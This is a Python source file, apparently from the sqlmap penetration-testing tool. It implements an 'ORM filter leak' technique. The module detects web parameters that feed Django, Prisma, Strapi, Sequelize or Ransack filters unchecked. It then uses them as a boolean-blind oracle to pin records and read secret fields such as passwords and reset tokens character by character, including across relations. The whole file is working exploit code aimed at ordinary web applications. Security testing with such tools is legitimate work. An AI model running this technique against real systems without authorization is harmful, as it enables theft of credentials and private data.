#!/usr/bin/env python

"""
Copyright (c) 2006-2027 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

"""
ORM filter leak ('--orm').

An application that hands request parameters over to a filter of an ORM as they came (e.g. Django
'filter(**request.GET)', Prisma and Sequelize 'where: req.query', Ransack 'ransack(params[:q])') lets the sender choose
the column, the operator and the relation. Values are bound, hence there is no SQL injection, but
'author__password__startswith=a' still answers a question about the password.

  detect   the parameter is sent under the name with an operator - matching and random value have to give
           two different (stable) responses, while an operator that doesn't exist must not act the same
  confirm  something that the application would hardly offer on its own (e.g. range of the primary key) works
  extract  records of the model and of the related ones are pinned by a key, and their (mostly secret)
           fields are read character by character, no matter if the application ever shows them

Names of the fields and relations are taken from the error messages, if those are shown, or guessed.
"""

import copy
import json
import os
import re

from collections import namedtuple

from lib.core.common import beep
from lib.core.common import isDigit
from lib.core.common import randomStr
from lib.core.common import removePostHintPrefix
from lib.core.common import singleTimeWarnMessage
from lib.core.common import urldecode
from lib.core.convert import getUnicode
from lib.core.convert import htmlUnescape
from lib.core.data import conf
from lib.core.data import logger
from lib.core.enums import CUSTOM_LOGGING
from lib.core.enums import PLACE
from lib.core.settings import ORM_COMMON_FIELDS
from lib.core.settings import ORM_COMMON_RELATIONS
from lib.core.settings import ORM_ERROR_REGEX
from lib.core.settings import ORM_KEY_CANDIDATES
from lib.core.settings import ORM_LONG_FIELDS
from lib.core.settings import ORM_MAX_LENGTH
from lib.core.settings import ORM_MAX_RECORDS
from lib.core.settings import SQLMAP_ENVIRONMENT_PREFIX
from lib.core.settings import UPPER_RATIO_BOUND
from lib.request.connect import Connect as Request
from lib.techniques.odata.inject import _CS_ORDS
from lib.techniques.odata.inject import _splitPoint
from lib.utils.nonsql import blockedStatus
from lib.utils.nonsql import InconclusiveError
from lib.utils.nonsql import quote as _quote
from lib.utils.nonsql import ratio as _ratio
from lib.utils.nonsql import reportFinding
from lib.utils.nonsql import reportRecords
from lib.utils.nonsql import resolveBit
from lib.utils.nonsql import skipParameter
from lib.utils.nonsql import stripReflection
from lib.utils.nonsql import userDecision
from lib.utils.nonsql import userOracleActive
from thirdparty import six

SENTINEL = randomStr(length=10, lowercase=True)

ORM_PLACES = (PLACE.GET, PLACE.POST, PLACE.CUSTOM_POST)

# (Known) biggest value of a (signed 64-bit) numeric key
MAX_KEY = 9 * 10 ** 18

# Condition of the filter (Note: path is a tuple of relation names ending with the name of a field)
Condition = namedtuple("Condition", ("path", "operator", "value"))

# Place inside of the request where the names used by the filter are. In case of a JSON, 'document' is the parsed
# one, while 'container' is a path to the object with the names. Otherwise, 'container' has the leading names of
# the bracket notation (e.g. 'filter' in 'filter[title]')
Slot = namedtuple("Slot", ("place", "parameter", "document", "container", "key", "field", "value"))


# Parts of the responses that have nothing to do with the filter: 'common' to all of them, and those (i.e. their beginnings) that are
# 'volatile' (e.g. anti-CSRF token). Without it a single shown record would be lost inside of a big page
_layout = {"common": set(), "volatile": ()}


def _random():
    """Value which is found nowhere, recognizable in the response (Note: see _send())"""
    return SENTINEL + randomStr(length=3, lowercase=True)


class Django(object):
    """Keyword arguments (e.g. 'author__password__startswith=a')"""

    name = "Django ORM"
    title = "Django ORM lookup boolean-based blind"
    keys = ("pk", "id")
    block = len(_CS_ORDS)
    lists = False
    operators = {"equals": "exact", "contains": "contains", "starts": "startswith", "gt": "gt", "gte": "gte", "lt": "lt", "lte": "lte"}
    lookups = r"__(i?exact|i?contains|i?startswith|i?endswith|i?regex|gte?|lte?|in|range|isnull|date|year|search)\Z"

    @staticmethod
    def split(names):
        return names[:-1], re.sub(Django.lookups, "", names[-1])

    @staticmethod
    def escape(value):
        return "".join(_ if re.search(r"[A-Za-z0-9]", _) else "\\%s" % _ for _ in value)

    @staticmethod
    def build(conditions):
        retVal = {}
        for path, operator, value in conditions:
            if operator == "present":
                operator, value = "regex", "."
            elif operator == "any":
                operator, value = "regex", "^(%s)" % '|'.join(Django.escape(_) for _ in value)
            elif operator == "exclude":                                    # Note: not to collide with the one from above
                operator, value = "iregex", "^(?!(%s)$)" % '|'.join(Django.escape(_) for _ in value)
            else:
                operator = Django.operators.get(operator, operator)
            retVal["__".join(path + (operator,))] = value
        return retVal

    @staticmethod
    def proof(field):
        """Pairs of conditions (matching and not) that a list of declared filters wouldn't have"""
        yield Condition((field,), "present", None), Condition((field,), "regex", _random())

    @staticmethod
    def names(fetch, path):
        """Names listed by the error message (Note: only for the model itself)"""
        if not path:
            match = re.search(r"Choices are: ([\w, ]+)", fetch([Condition((_random(),), "equals", "1")]))
            for name in (match.group(1).split(", ") if match else ()):
                yield name, None


class Prisma(object):
    """Nested objects (e.g. 'author[password][startsWith]=a' or '{"author": {"password": {"startsWith": "a"}}}')"""

    name = "Prisma"
    title = "Prisma filter object boolean-based blind"
    keys = ("id",)
    block = 16                                                             # Note: parsers of the query string limit the length of lists
    lists = True
    operators = {"equals": "equals", "contains": "contains", "starts": "startsWith", "gt": "gt", "gte": "gte", "lt": "lt", "lte": "lte", "present": "not", "exclude": "notIn", "any": "OR"}
    pattern = {}                                                           # Note: form of the value for operators that don't have it on their own
    lookups = r"\A(equals|not|in|notIn|contains|startsWith|endsWith|gte?|lte?|mode|search)\Z"

    @classmethod
    def split(cls, names):
        if len(names) > 1 and re.search(cls.lookups, names[-1]):
            names = names[:-1]
        return names[:-1], names[-1]

    @staticmethod
    def locate(tree, path):
        """Object that holds the field, along with the name of the field inside of it"""
        for name in path[:-1]:
            tree = tree.setdefault(name, {})
        return tree, path[-1]

    @classmethod
    def build(cls, conditions):
        retVal = {}
        for path, operator, value in conditions:
            node, name = cls.locate(retVal, path)
            if operator == "any":
                node[cls.operators["any"]] = [{name: {cls.operators["starts"]: cls.pattern.get("starts", "%s") % _}} for _ in value]
            else:
                value = SENTINEL if operator == "present" else cls.pattern[operator] % value if operator in cls.pattern else value
                node.setdefault(name, {})[cls.operators.get(operator, operator)] = value
        return retVal

    @staticmethod
    def proof(field):
        return ()                                                          # Note: accepted object is the flaw itself

    @staticmethod
    def names(fetch, path):
        page = fetch([Condition(path + ((() if path and path[-1] == "some" else ("is",)) if path else ()) + (_random(),), "equals", "1")])
        for name, kind in re.findall(r"\?\s+(\w+)\?:\s*([^\n]+)", htmlUnescape(page)):
            if name not in ("AND", "OR", "NOT"):
                yield name, "list" if "ListRelationFilter" in kind else "relation" if "WhereInput" in kind else "field"


class Strapi(Prisma):
    """The same, with own names of the operators (e.g. 'filters[author][password][$startsWith]=a')"""

    name = "Strapi"
    title = "Strapi filter boolean-based blind"
    lists = False
    operators = {"equals": "$eq", "contains": "$contains", "starts": "$startsWith", "gt": "$gt", "gte": "$gte", "lt": "$lt", "lte": "$lte", "present": "$ne", "exclude": "$notIn", "any": "$or"}
    lookups = r"\A\$\w+\Z"

    @staticmethod
    def names(fetch, path):
        return ()


class Sequelize(Strapi):
    """Here, field of a relation has a name of its own (e.g. '$author.password$[$like]=a%')"""

    name = "Sequelize"
    title = "Sequelize operator boolean-based blind"
    operators = dict(Strapi.operators, contains="$like", starts="$like")
    pattern = {"contains": "%%%s%%", "starts": "%s%%"}

    @staticmethod
    def locate(tree, path):
        return tree, "$%s$" % ".".join(path) if len(path) > 1 else path[0]


class Ransack(object):
    """Names with a predicate (e.g. 'q[author_password_start]=a')"""

    name = "Ransack"
    title = "Ransack predicate boolean-based blind"
    keys = ("id",)
    block = 16
    lists = False
    operators = {"equals": "eq", "contains": "cont", "starts": "start", "gte": "gteq", "lte": "lteq", "any": "start_any", "exclude": "not_in"}
    lookups = r"_(not_)?(eq|i?_?cont|start|end|matches|in|gt|gteq|lt|lteq|true|false|present|blank|null)(_any|_all)?\Z"

    @staticmethod
    def split(names):
        return names[:-1], re.sub(Ransack.lookups, "", names[-1])

    @staticmethod
    def build(conditions):
        retVal = {}
        for path, operator, value in conditions:
            operator, value = ("not_eq", SENTINEL) if operator == "present" else (Ransack.operators.get(operator, operator), value)
            retVal["_".join(path + (operator,))] = value
        return retVal

    @staticmethod
    def proof(field):
        return ()

    @staticmethod
    def names(fetch, path):
        return ()


DIALECTS = (Django, Sequelize, Strapi, Prisma, Ransack)


def _flatten(names, value):
    """
    Turns (nested) value into pairs of the bracket notation

    >>> _flatten(["q"], {"a_in": [1, 2]}) == [("q[a_in][]", 1), ("q[a_in][]", 2)]
    True
    >>> _flatten([], {"OR": [{"a": {"b": "c"}}]}) == [("OR[0][a][b]", "c")]
    True
    """

    if isinstance(value, dict):
        return [_ for name in value for _ in _flatten(names + [name], value[name])]
    elif isinstance(value, list):
        return [_ for index, item in enumerate(value) for _ in _flatten(names + [str(index) if isinstance(item, dict) else ""], item)]

    return [(names[0] + "".join("[%s]" % _ for _ in names[1:]), int(value) if isinstance(value, bool) else value)]


def _merge(target, source):
    for name, value in source.items():
        if isinstance(value, dict) and isinstance(target.get(name), dict):
            _merge(target[name], value)
        else:
            target[name] = value


def _delim():
    return conf.paramDel or '&'


def _pairs(place):
    """Parameters of the request as pairs of decoded names and values"""

    retVal = []
    for part in (conf.parameters.get(place) or "").split(_delim()):
        if part:
            name, _, value = part.partition('=')
            retVal.append((urldecode(name, convall=True), urldecode(value, convall=True)))
    return retVal


def _parse(text):
    try:
        retVal = json.loads(text)
    except (TypeError, ValueError):
        retVal = None
    return retVal if isinstance(retVal, (dict, list)) else None


def _locate(node, key, path=()):
    """Path to the (first) object having the given key"""

    if isinstance(node, dict) and key in node:
        return path
    for name, child in (node.items() if isinstance(node, dict) else enumerate(node) if isinstance(node, list) else ()):
        retVal = _locate(child, key, path + (name,))
        if retVal is not None:
            return retVal
    return None


def _slot(dialect, place, parameter):
    """Finds out where the filter is, along with the name and value of the tested field (None if not usable)"""

    if place == PLACE.CUSTOM_POST:
        key, document = removePostHintPrefix(parameter), _parse(conf.data)
        container = _locate(document, key)
        if container is None:
            return None
        node = document
        for name in container:
            node = node[name]
        value = node[key]
        if isinstance(value, dict):                                        # Note: e.g. {"where": {}}
            container, key, value = container + (key,), None, None
    else:
        value = next((value for name, value in _pairs(place) if name == parameter), None)
        document = _parse(value)
        if isinstance(document, dict):                                     # Note: e.g. ?where={"title": "x"}
            container, node = (), document
            key, value = next(((name, _) for name, _ in document.items() if not isinstance(_, (dict, list))), (None, None))
            if key is None and document:
                key = next(iter(document))
                value = next(iter(document[key].values()), None) if isinstance(document[key], dict) else None
        else:
            document, names = None, tuple(re.findall(r"[^\[\]]+", parameter))
            if not names:
                return None
            container, field = dialect.split(names)
            return Slot(place, parameter, None, container, parameter, field, value)

    if key is None:
        return Slot(place, parameter, document, container, None, None, None)

    names, field = dialect.split(tuple(container) + (key,))
    if len(names) < len(container):                                        # Note: e.g. {"title": {"contains": "x"}}
        container, key = names, field

    return Slot(place, parameter, document, container, key, field, None if isinstance(value, (dict, list)) else value)


def _render(slot, tree, drop):
    """
    Request parameters (or body) having the given conditions. In case of a set 'drop', the original condition is left out
    """

    if slot.document is not None:
        document = node = copy.deepcopy(slot.document)
        for name in slot.container:
            node = node[name]
        if drop and slot.key is not None:
            node.pop(slot.key, None)
        _merge(node, tree)
        text = json.dumps(document)
        if slot.place == PLACE.CUSTOM_POST:
            return text, ()
        pairs = [(name, text if name == slot.parameter else value) for name, value in _pairs(slot.place)]
        added = ()
    else:
        added = _flatten(list(slot.container), tree)
        names = set(name for name, _ in added)
        pairs = [(name, value) for name, value in _pairs(slot.place) if not (drop and name == slot.parameter) and name not in names]
        pairs.extend(added)

    return _delim().join("%s=%s" % (_quote(name, safe="[]"), _quote(getUnicode(value))) for name, value in pairs), added


def _send(slot, dialect, conditions, drop=True, raw=False):
    """
    One request with the given conditions. Returns None when the response is not usable as an answer (Note: 'raw' keeps the
    body of an error)
    """

    payload, added = _render(slot, dialect.build(conditions), drop)
    skipUrlEncode, conf.skipUrlEncode = conf.skipUrlEncode, True

    try:
        logger.log(CUSTOM_LOGGING.PAYLOAD, payload if slot.place == PLACE.CUSTOM_POST else urldecode(payload, convall=True))
        page, _, code = Request.getPage(raise404=False, silent=True, **{"get" if slot.place == PLACE.GET else "post": payload})
    except Exception as ex:
        logger.debug("ORM probe request failed: %s" % getUnicode(ex))
        return None
    finally:
        conf.skipUrlEncode = skipUrlEncode

    page = getUnicode(page or "")
    if raw:
        return page
    if blockedStatus(code) or (code and code >= 400) or re.search(ORM_ERROR_REGEX, page):
        return None

    # Note: (short) values from the conditions are left as is, because those can be a part of the shown records too
    page = stripReflection(page, payload)
    for name, value in added:
        page = stripReflection(page, "%s=%s" % (name, value))
        page = stripReflection(page, name)
    return _strip(re.sub(r"%s\w*" % SENTINEL, "", page))


def _chunks(page):
    return re.sub(r"([<,])", r"\n\1", page).split("\n")


def _strip(page):
    """Leaves out the parts of the page that don't depend on the filter"""

    if not any(_layout.values()):
        return page
    return "\n".join(_ for _ in _chunks(page) if _ not in _layout["common"] and not (_layout["volatile"] and _.startswith(_layout["volatile"])))


def _learn(first, again, other):
    """Finds out the layout from two responses to the same request, and a response to the different one"""

    _layout.update(common=set(), volatile=())
    if None in (first, again, other) or userOracleActive():
        return

    first, again, other = (_chunks(_) for _ in (first, again, other))
    prefixes = (os.path.commonprefix(_) for _ in zip([_ for _ in first if _ not in set(again)], [_ for _ in again if _ not in set(first)]))
    _layout["volatile"] = tuple(set(_ for _ in prefixes if len(_) > 5))
    _layout["common"] = set(first) & set(other)


def _same(first, second):
    return first is not None and second is not None and _ratio(first, second) >= UPPER_RATIO_BOUND


def _differ(truthy, falsy):
    if truthy is None or falsy is None:
        return False
    if userOracleActive():
        return userDecision(truthy) is True and userDecision(falsy) is False
    return not _same(truthy, falsy)


class Oracle(object):
    """Answers questions about the records through one confirmed injection point"""

    def __init__(self, slot, dialect, drop, empty):
        self.slot = slot
        self.dialect = dialect
        self.drop = drop
        self.empty = empty
        self.sets = {}                                                     # if a set of characters can be asked about at once (by the depth of a path)
        self.insensitive = False
        self.wildcards = None

    def send(self, conditions, raw=False):
        return _send(self.slot, self.dialect, conditions, self.drop, raw)

    def some(self, conditions):
        """If there is any record that fits (Note: used when it is not known how many of those there are)"""
        return _differ(self.send(conditions), self.empty)

    def pinned(self, pin):
        """Function telling if the pinned record fits additional conditions too (None if not usable)"""

        model = self.send([pin])
        if not _differ(model, self.empty):
            return None

        def retVal(conditions):
            conditions = [pin] + conditions
            page = self.send(conditions)
            if userOracleActive() and page is not None:
                return bool(userDecision(page))
            return resolveBit(page, model, self.empty, lambda: self.send(conditions))

        retVal.page = model
        return retVal


def _pairsFor(slot, dialect, textual):
    """Matching and non-matching conditions used for the detection, as (function, drop)"""

    path, value = (slot.field,), slot.value
    text = value if isinstance(value, six.string_types) else None

    if textual:
        if slot.field and value in (None, ""):
            yield lambda operators: ([Condition(path, operators("present"), None)], [Condition(path, operators("starts"), _random())]), True
        elif slot.field and text:
            yield lambda operators: ([Condition(path, operators("contains"), text)], [Condition(path, operators("contains"), _random())]), True
        return

    if slot.field and value not in (None, "") and not isinstance(value, bool) and (text is None or isDigit(text)):
        yield lambda operators: ([Condition(path, operators("gte"), value), Condition(path, operators("lte"), value)], [Condition(path, operators("gt"), value), Condition(path, operators("lt"), value)]), True

    for drop in (True, False) if slot.key else (False,):
        for key in dialect.keys:
            yield lambda operators, key=key: ([Condition((key,), operators("gte"), 0)], [Condition((key,), operators("lt"), 0)]), drop


def _detect(dialect, place, parameter, textual):
    """
    Returns oracle and the matching condition, if the names from the request are used by the filter. Here, 'textual' is for operators
    that work with texts, as those tell frameworks apart, while the names of the numeric ones are often the same
    """

    slot = _slot(dialect, place, parameter)
    if slot is None:
        return None, None

    for pair, drop in _pairsFor(slot, dialect, textual):
        def fetch(operators=lambda _: _):
            return [_send(slot, dialect, _, drop) for _ in pair(operators)]

        _layout.update(common=set(), volatile=())
        truthy, falsy = fetch()
        if truthy is None or falsy is None or truthy == falsy:
            continue

        _learn(truthy, _send(slot, dialect, pair(lambda _: _)[0], drop), falsy)
        truthy, falsy = fetch()
        if not _differ(truthy, falsy):
            continue

        # both have to be stable (Note: random value is different each time)
        if not all(_same(first, truthy) and _same(second, falsy) for first, second in (fetch() for _ in range(2))):
            continue

        # response to an operator that doesn't exist must not depend on the value in the same way (e.g. search for any of the values)
        bogus = randomStr(length=6, lowercase=True)
        first, second = fetch(lambda _: bogus + _)
        if _differ(first, second) and _same(first, truthy) and _same(second, falsy):
            continue

        oracle, conditions = Oracle(slot, dialect, drop, falsy), pair(lambda _: _)[0]
        if textual or not issubclass(dialect, Strapi) or oracle.some([Condition(conditions[0].path, "starts", "")]):
            return oracle, conditions

    return None, None


def _confirm(oracle, conditions):
    """Conditions that work, although the application hardly offers them on its own (None if it seems to have a list of the allowed ones)"""

    dialect = oracle.dialect
    pairs = [(Condition((key,), "gte", 0), Condition((key,), "lt", 0)) for key in dialect.keys]
    if conditions[0].path[0] in dialect.keys or issubclass(dialect, Prisma):          # Note: the rest has got an object where a text is expected
        return conditions
    pairs.extend(dialect.proof(conditions[0].path[0]))
    return next((conditions + [first] for first, second in pairs if oracle.some(conditions + [first]) and not oracle.some(conditions + [second])), None)


def _isText(oracle, path):
    """If there is a (readable) field - ignored one would fit a random value too"""

    page = oracle.send([Condition(path, "starts", _random())])
    return page is not None and not _differ(page, oracle.empty) and oracle.some([Condition(path, "present", None)])


def _isNumber(oracle, path):
    return oracle.some([Condition(path, "gte", 0)]) and not oracle.some([Condition(path, "lt", 0)]) and not oracle.some([Condition(path, "gte", MAX_KEY)])


def _nextNumber(oracle, path, last):
    """Lowest value greater than the last one (None if there are no more)"""

    if not oracle.some([Condition(path, "gt", last)]):
        return None

    low, step = last + 1, 1
    while not oracle.some([Condition(path, "gt", last), Condition(path, "lte", last + step)]):
        low, step = last + step + 1, step * 8
        if step > MAX_KEY:
            return None

    high = last + step
    while low < high:
        middle = (low + high) // 2
        if oracle.some([Condition(path, "gt", last), Condition(path, "lte", middle)]):
            high = middle
        else:
            low = middle + 1

    return low


def _nextChar(oracle, ask, path, prefix):
    """Next character of the value starting with the given prefix (None if there is none)"""

    candidates = [_ for _ in _CS_ORDS if not (oracle.insensitive and chr(_).isupper()) and not (oracle.wildcards and chr(_) in "%_")]

    def member(ordinals):
        return ask([Condition(path, "any", [prefix + chr(_) for _ in ordinals])])

    if oracle.sets.get(len(path)) is None:
        try:
            oracle.sets[len(path)] = not ask([Condition(path, "any", [_random(), _random()])])
        except InconclusiveError:
            oracle.sets[len(path)] = False

    if oracle.sets[len(path)]:
        for start in range(0, len(candidates), oracle.dialect.block):
            block = candidates[start:start + oracle.dialect.block]
            if member(block):
                while len(block) > 1:
                    index = _splitPoint(block)
                    block = block[:index] if member(block[:index]) else block[index:]
                return chr(block[0])
        if prefix:
            return None

    for ordinal in candidates:
        if ask([Condition(path, "starts", prefix + chr(ordinal))]):
            oracle.sets[len(path)] = False                                 # Note: sets are not supported if those have found nothing
            return chr(ordinal)

    return None


def _readText(oracle, ask, path):
    """Value of the field (None if it is NULL or empty)"""

    if not ask([Condition(path, "present", None)]):
        return None

    if oracle.wildcards is None:                                           # Note: Prisma doesn't escape them
        oracle.wildcards = ask([Condition(path, "starts", "%")])

    retVal, exact = "", False
    while len(retVal) < ORM_MAX_LENGTH:
        char = _nextChar(oracle, ask, path, retVal)
        if char is None:
            exact = ask([Condition(path, "equals", retVal)])
            if exact or not (oracle.wildcards and ask([Condition(path, "starts", retVal + "_")])):
                break
            # Note: escaping works on some of the DBMSes (e.g. PostgreSQL), while on others this is a guess resolved by _restoreCase()
            char = '%' if ask([Condition(path, "starts", "%s\\%%" % retVal)]) else '_'
        retVal += char
    else:
        singleTimeWarnMessage("some of the values are longer than %d characters, so those are truncated (raise the limit with environment variable '%s_ORM_MAX_LENGTH')" % (ORM_MAX_LENGTH, SQLMAP_ENVIRONMENT_PREFIX))
        return retVal

    if not retVal:
        return None

    swapped = retVal.swapcase()
    if swapped != retVal:
        if not oracle.insensitive:
            oracle.insensitive = ask([Condition(path, "any" if oracle.sets.get(len(path)) else "starts", [swapped] if oracle.sets.get(len(path)) else swapped)])

    if oracle.insensitive or (not exact and "_" in retVal):
        retVal, exact = _restoreCase(ask, path, retVal)

    if not exact:
        logger.warning("value '%s' of the field '%s' is probably not exact (e.g. because of characters outside of the ASCII)" % (retVal, ".".join(path)))

    return retVal


def _restoreCase(ask, path, value):
    """
    Finds the letter case (and '%' mistaken for '_') of the value found by the case-insensitive search with wildcards, by comparing it
    with those that differ in a single character. Returns value along with the flag if it is the right one
    """

    if ask([Condition(path, "equals", value)]) and ask([Condition(path, "equals", value.swapcase())]):
        singleTimeWarnMessage("the back-end DBMS ignores the letter case, so the case of the retrieved letters is not known")
        return value.lower(), True

    for binary in (True, False):                                           # Note: 'A' < 'a' (e.g. SQLite) or 'a' < 'A' (e.g. PostgreSQL with a regular locale)
        retVal = ""
        for index, char in enumerate(value):
            if char.isalpha():
                if binary:
                    char = char.lower() if ask([Condition(path, "gte", retVal + char.lower())]) else char.upper()
                else:
                    char = char.upper() if ask([Condition(path, "gte", retVal + char.upper() + value[index + 1:].lower())]) else char.lower()
            elif char == '_' and binary:
                char = '_' if ask([Condition(path, "gte", "%s_" % retVal)]) else '%'
            retVal += char
        if ask([Condition(path, "equals", retVal)]):
            return retVal, True

    return value.lower(), False


def _keys(oracle, prefix):
    """Conditions pinning the records of the model, one by one, as (name, value, condition)"""

    dialect, count = oracle.dialect, 0

    for name in dialect.keys:
        path = prefix + (name,)
        if _isNumber(oracle, path):
            value = -1
            while count < ORM_MAX_RECORDS:
                value = _nextNumber(oracle, path, value)
                if value is None or not oracle.some([Condition(path, "equals", value)]):
                    break
                yield name, value, Condition(path, "equals", value)
                count += 1
            if count:
                return

    for name in dialect.keys + ORM_KEY_CANDIDATES:
        path, seen = prefix + (name,), []
        if not _isText(oracle, path):
            continue
        while count < ORM_MAX_RECORDS:
            others = [Condition(path, "exclude", list(seen))] if seen else []
            try:
                value = _readText(oracle, lambda conditions: oracle.some(others + conditions), path)
            except InconclusiveError:
                break
            if value is None or value in seen or not oracle.some([Condition(path, "equals", value)]):
                break
            seen.append(value)
            yield name, value, Condition(path, "equals", value)
            count += 1
        if count:
            return


def _camel(name):
    """
    >>> _camel("reset_token")
    'resetToken'
    """

    return re.sub(r"_(\w)", lambda match: match.group(1).upper(), name)


def _candidates(oracle, prefix):
    """Names of the fields and relations to be tried"""

    known = list(oracle.dialect.names(lambda conditions: oracle.send(conditions, raw=True) or "", prefix))
    if known:
        logger.info("names of the fields found in the error message%s: %s" % (" (relation '%s')" % ".".join(prefix) if prefix else "", ", ".join(name for name, _ in known)))

    fields = [name for name, kind in known if kind in (None, "field")] or list(ORM_COMMON_FIELDS)
    relations = [((name,), kind) for name, kind in known if kind != "field"] or [((name,), None) for name in ORM_COMMON_RELATIONS]

    if not known and issubclass(oracle.dialect, Prisma):
        fields = [name for _ in fields for name in ((_, _camel(_)) if "_" in _ else (_,))]
        relations = [((_camel(name[0]),), kind) for name, kind in relations]
    if conf.col:
        fields = [_.strip() for _ in conf.col.split(',')]
    if conf.tbl:                                                           # Note: e.g. '-T author.team'
        wanted = [tuple(_.strip().split('.')) for _ in conf.tbl.split(',')]
        relations = [((_[len(prefix)],), None) for _ in wanted if len(_) > len(prefix) and _[:len(prefix)] == tuple(name for name in prefix if name != "some")]
    if oracle.dialect.lists:
        relations = [(name + ("some",) if kind == "list" or (kind is None and name[0].endswith('s')) else name) for name, kind in relations]
    else:
        relations = [name for name, _ in relations]

    names = set(_[0] for _ in relations)
    return fields, [_ for _ in relations if _[0] not in prefix and not (_[0].endswith("_id") and _[0][:-3] in names)]     # Note: column of the very same relation


def _isFlag(ask, path):
    """If the field has a boolean value (Note: ignored condition would fit both of them)"""

    return re.search(r"(?i)\Ais_?[a-z]|admin|staff|superuser|root", path[-1]) is not None and ask([Condition(path, "equals", True)]) != ask([Condition(path, "equals", False)])


def _dump(oracle, prefix, fields):
    """Reads fields of the records (None if the model is not reachable)"""

    label = ".".join(_ for _ in prefix if _ != "some")
    columns, rows, key, texts = None, [], None, []

    for key, value, pin in _keys(oracle, prefix):
        if len(rows) >= ORM_MAX_RECORDS:
            break

        ask = oracle.pinned(pin)
        if ask is None:
            continue

        if columns is None:
            columns = []
            for name in fields:
                if name in (key, "id", "pk") or re.search(ORM_LONG_FIELDS, name) or any(_.replace("_", "").lower() == name.replace("_", "").lower() for _ in columns):      # Note: same one under the name of its column (e.g. Strapi)
                    continue
                path = prefix + (name,)
                try:
                    if _isFlag(ask, path):
                        columns.append(name)
                        continue
                except InconclusiveError:
                    pass
                if _isText(oracle, path):
                    columns.append(name)
                    texts.append(name)
            if columns:
                logger.info("reachable fields of the %s: %s" % ("relation '%s'" % label if prefix else "filtered model", ", ".join([key] + columns)))

        if not columns:
            break

        row = {key: value}
        for name in list(columns):
            path = prefix + (name,)
            try:
                if name in texts:
                    row[name] = _readText(oracle, ask, path)
                else:
                    row[name] = "true" if ask([Condition(path, "equals", True)]) else "false"
            except InconclusiveError:
                logger.warning("retrieval of the field '%s' aborted (responses are inconclusive)" % ".".join(path))
                row[name] = "?"
            if not prefix and row[name] not in (None, "?") and name in texts and row[name] in ask.page:
                logger.debug("skipping field '%s' as its value is shown by the application anyway" % name)
                columns.remove(name)
                row.pop(name)
            elif row[name]:
                logger.info("retrieved: %s.%s = %s" % (label or "record", name, row[name]))
        rows.append(row)

    if key is None:
        return False

    if len(rows) >= ORM_MAX_RECORDS:
        logger.warning("reached the limit of %d records (raise it with environment variable '%s_ORM_MAX_RECORDS')" % (ORM_MAX_RECORDS, SQLMAP_ENVIRONMENT_PREFIX))

    if columns:
        names = [key] + columns
        reportRecords("ORM: records of the %s read through the filter [%d]" % ("relation '%s'" % label if prefix else "filtered model", len(rows)), label or "Filtered model", names, [[row.get(name) for name in names] for row in rows])

    return True


def _dumpAll(oracle):
    queue, found = [()], 0

    while queue:
        prefix = queue.pop(0)
        fields, relations = _candidates(oracle, prefix)

        wanted = [tuple(_.strip().split('.')) for _ in conf.tbl.split(',')] if conf.tbl else None
        plain = tuple(_ for _ in prefix if _ != "some")
        if wanted is None or plain in wanted:
            if _dump(oracle, prefix, fields):
                found += 1
            elif not prefix:
                logger.debug("no usable key found for the filtered model")

        if len(plain) < 2:
            for name in relations:
                path = prefix + name
                if any(_isNumber(oracle, path + (_,)) or _isText(oracle, path + (_,)) for _ in oracle.dialect.keys + (ORM_KEY_CANDIDATES if oracle.slot.document is None else ())):
                    logger.info("found relation '%s'" % ".".join(_ for _ in path if _ != "some"))
                    queue.append(path)

    if not found:
        logger.info("no records could be read (Note: names of the relations and fields can be provided with options '-T' and '-C')")


def ormScan():
    global SENTINEL
    SENTINEL = randomStr(length=10, lowercase=True)

    debugMsg = "'--orm' is self-contained: it checks if names of the fields and operators used by a filter of an ORM can be "
    debugMsg += "chosen through the request, and reads the records reachable that way. Options '-T' and '-C' can be used for names of "
    debugMsg += "the relations and fields, while other SQL enumeration switches (e.g. --banner, --dbs) are ignored"
    logger.debug(debugMsg)

    if not conf.paramDict:
        logger.error("no parameter(s) found for testing (e.g. provide GET parameters or option '--data')")
        return

    tested = found = 0

    for place in (_ for _ in ORM_PLACES if _ in conf.paramDict):
        for parameter in list(conf.paramDict[place].keys()):
            if skipParameter(place, parameter):
                continue

            tested += 1
            logger.info("testing ORM filter leak on %s parameter '%s'" % (place, parameter))

            for textual, dialect in ((textual, dialect) for textual in (True, False) for dialect in DIALECTS):
                oracle, conditions = _detect(dialect, place, parameter, textual)
                if oracle is None:
                    continue

                conditions = _confirm(oracle, conditions)
                if conditions is None:
                    logger.info("%s parameter '%s' accepts operators of the filter, but seemingly only the allowed ones" % (place, parameter))
                    continue

                found += 1
                if conf.beep:
                    beep()

                logger.info("%s parameter '%s' is vulnerable to ORM filter leak (framework: '%s')" % (place, parameter, dialect.name))

                payload, _ = _render(oracle.slot, dialect.build(conditions), oracle.drop)
                reportFinding(parameter, place, "ORM filter leak", dialect.title, payload if place == PLACE.CUSTOM_POST else urldecode(payload, convall=True), dialect.name, name="")

                _dumpAll(oracle)
                break

            if found:                                                      # Note: other parameters go to the same filter
                break
        if found:
            break

    if not found:
        if tested:
            logger.warning("no parameter appears to be injectable via ORM filter (%d tested)" % tested)
        else:
            logger.warning("no parameters found to test for ORM filter leak")

    logger.info("ORM scan complete")
